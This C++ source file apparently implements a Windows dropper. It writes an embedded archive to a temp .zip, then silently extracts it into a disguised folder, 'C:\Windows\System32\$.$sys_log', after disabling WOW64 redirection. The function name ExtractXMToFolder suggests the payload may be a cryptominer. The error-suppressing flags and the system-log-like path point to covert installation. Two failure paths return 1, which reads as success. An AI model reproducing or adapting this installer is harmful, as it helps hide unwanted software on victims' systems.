#include <windows.h>
#include <shldisp.h>
#include <comutil.h>
#include <iostream>
#include <string>
#include <vector>
#include <algorithm>
#include "rawData.h"


bool WriteFileFromMemory(const wchar_t* filename, const unsigned char* data, size_t size)
{
    HANDLE hFile = CreateFileW(filename, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    bool result = false;
    size_t offset = 0;

    while (offset < size)
    {
        DWORD chunk = static_cast<DWORD>(std::min<size_t>(size - offset, 1024 * 1024));
        DWORD written = 0;

        if (!WriteFile(hFile, data + offset, chunk, &written, nullptr)) break;
        if (written != chunk) break;

        offset += written;
    }

    if (offset == size) result = true;
    CloseHandle(hFile);
    return result;
}

bool ExtractZip(const std::wstring& zipFile, const std::wstring& destination)
{
    CreateDirectoryW(destination.c_str(), nullptr);

    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED | COINIT_DISABLE_OLE1DDE);
    if (FAILED(hr)) return false;

    bool success = false;
    IShellDispatch* pShellDispatch = nullptr;

    hr = CoCreateInstance(CLSID_Shell, nullptr, CLSCTX_INPROC_SERVER, IID_IShellDispatch, (void**)&pShellDispatch);
    if (SUCCEEDED(hr))
    {
        Folder* pToFolder = nullptr;
        VARIANT varTarget;
        VariantInit(&varTarget);
        varTarget.vt = VT_BSTR;
        varTarget.bstrVal = SysAllocString(destination.c_str());

        hr = pShellDispatch->NameSpace(varTarget, &pToFolder);
        VariantClear(&varTarget);

        if (SUCCEEDED(hr) && pToFolder != nullptr)
        {
            Folder* pFromFolder = nullptr;
            VARIANT varZip;
            VariantInit(&varZip);
            varZip.vt = VT_BSTR;
            varZip.bstrVal = SysAllocString(zipFile.c_str());

            hr = pShellDispatch->NameSpace(varZip, &pFromFolder);
            VariantClear(&varZip);

            if (SUCCEEDED(hr) && pFromFolder != nullptr)
            {
                FolderItems* pFolderItems = nullptr;
                hr = pFromFolder->Items(&pFolderItems);

                if (SUCCEEDED(hr) && pFolderItems != nullptr)
                {
                    long expectedCount = 0;
                    pFolderItems->get_Count(&expectedCount);

                    VARIANT varItem;
                    VariantInit(&varItem);
                    varItem.vt = VT_DISPATCH;
                    varItem.pdispVal = pFolderItems;

                    VARIANT varOptions;
                    VariantInit(&varOptions);
                    varOptions.vt = VT_I4;
                    // FOF_NOERRORUI | FOF_SILENT | FOF_NOCONFIRMMKDIR
                    varOptions.lVal = 0x0400 | 0x0004 | 0x0200;

                    hr = pToFolder->CopyHere(varItem, varOptions);
                    if (SUCCEEDED(hr))
                    {
                        // Monitor the destination folder until item count matches the ZIP
                        FolderItems* pTargetItems = nullptr;
                        long currentCount = 0;
                        int timeouts = 0;

                        while (timeouts < 100) // Maximum 10-second timeout safety net
                        {
                            if (SUCCEEDED(pToFolder->Items(&pTargetItems)) && pTargetItems != nullptr)
                            {
                                pTargetItems->get_Count(&currentCount);
                                pTargetItems->Release();
                            }

                            if (currentCount >= expectedCount)
                            {
                                success = true;
                                break;
                            }

                            Sleep(100);
                            timeouts++;
                        }
                    }
                    pFolderItems->Release();
                }
                pFromFolder->Release();
            }
            pToFolder->Release();
        }
        pShellDispatch->Release();
    }

    CoUninitialize();
    return success;
}

BOOL ExtractXMToFolder()
{
    PVOID OldValue = NULL;
    BOOL IsWow64 = FALSE;
    IsWow64Process(GetCurrentProcess(), &IsWow64);
    if (IsWow64)
    {
        Wow64DisableWow64FsRedirection(&OldValue);
    }


    constexpr size_t rawDataSize = sizeof(rawData);
    const std::wstring destination = L"C:\\Windows\\System32\\$.$sys_log";

    wchar_t tempPath[MAX_PATH]{};
    if (!GetTempPathW(MAX_PATH, tempPath)) return 1;

    wchar_t tempFile[MAX_PATH]{};
    if (!GetTempFileNameW(tempPath, L"xmp", 0, tempFile)) return 1;

    // FIX: Force Windows Shell to recognize the file container type by giving it a .zip extension
    std::wstring fixedZipPath = tempFile;
    fixedZipPath += L".zip";

    // Clean old leftover handles if GetTempFileName left an empty file
    DeleteFileW(tempFile);

    if (!WriteFileFromMemory(fixedZipPath.c_str(), rawData, rawDataSize))
    {
        DeleteFileW(fixedZipPath.c_str());
		return FALSE;
    }

    bool success = ExtractZip(fixedZipPath, destination);

    // Clean up our custom formatted string path
    DeleteFileW(fixedZipPath.c_str());

    if (!success)
    {
        return FALSE;
    }

    return TRUE;
}